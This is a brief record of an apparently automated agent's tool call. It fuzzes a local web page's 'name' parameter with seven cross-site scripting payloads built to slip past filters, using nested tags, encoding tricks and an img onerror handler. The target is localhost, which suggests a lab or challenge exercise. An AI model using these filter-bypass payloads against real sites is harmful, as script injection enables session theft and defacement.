# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"fuzztag":true,"max-body-size":4096,"max-requests":10,"url":"http://127.0.0.1:33079/page{{params(q)}}","variables":{"q":["?name=\u003cscript\u003ealert('XSS')\u003c/script \u003e","?name=\u003c\u003cscript\u003escript\u003ealert('XSS')\u003c\u003c/script\u003e/script\u003e","?name=\u003cimg/src=x/onerror=alert('XSS')//","?name=%253Cscript%253Ealert('XSS')%253C/script%253E","?name=\u003cscrscriptipt\u003ealert('XSS')\u003c/scrscriptipt\u003e","?name=\u003cscript \u003ealert('XSS')\u003c/script\u003e","?name=\u003cscript\nalert('XSS')\n\u003c/script\u003e"]}},"identifier":"probe_bypass_variants"}
```

